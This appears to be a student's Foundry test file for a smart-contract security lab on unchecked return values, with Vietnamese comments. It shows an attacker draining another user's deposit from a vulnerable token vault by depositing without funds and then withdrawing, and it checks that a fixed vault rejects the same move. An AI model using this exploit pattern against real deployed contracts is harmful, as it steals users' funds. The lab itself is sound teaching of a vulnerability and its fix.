// Nguyễn Thị Trà My_23127428
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {SilentToken} from "../src/lab3-unchecked-return/SilentToken.sol";
import {TokenVault, IToken} from "../src/lab3-unchecked-return/TokenVault.sol";
import {TokenVaultFixed} from "../src/lab3-unchecked-return/TokenVaultFixed.sol";

contract Lab3UncheckedReturnTest is Test {
    SilentToken token;
    TokenVault vault;
    TokenVaultFixed vaultFixed;
    address alice = makeAddr("alice");
    address attacker = makeAddr("attacker");

    function setUp() public {
        token = new SilentToken();
        vault = new TokenVault(IToken(address(token)));
        vaultFixed = new TokenVaultFixed(IToken(address(token)));
                
        // Alice co 200 token va gui het vao vault
        token.mint(alice, 200);
        vm.startPrank(alice);
        token.approve(address(vault), 100);
        vault.deposit(100);

        token.approve(address(vaultFixed), 100);
        vaultFixed.deposit(100);
        vm.stopPrank();
        // attacker co 0 token
    }

    function test_AttackWorksOnVulnerable() public {
        // TODO: attacker khong co token nao. Lam sao lay duoc 100 token cua Alice?
        // Goi y: doc ky SilentToken.transferFrom khi khong du tien thi lam gi.
        vm.startPrank(attacker);
        vault.deposit(100); // transferFrom return false nhưng deposit ko check -> ghi giá trị ảo
        vault.withdraw(100); // rút được tiền thật 
        vm.stopPrank();

        // TODO: kiem tra token.balanceOf(attacker) == 100
        assertEq(token.balanceOf(attacker), 100);
        assertEq(token.balanceOf(address(vault)), 0);
    }

    // TODO: viet test_AttackFailsOnFixed().
    function test_AttackFailsOnFixed() public{
        vm.startPrank(attacker);
        vm.expectRevert("Transfer failed");
        vaultFixed.deposit(100); // transferFrom return false và deposit có check 
        vm.stopPrank();

        assertEq(vaultFixed.deposits(attacker), 0);
        assertEq(token.balanceOf(address(vaultFixed)), 100);
    }
}
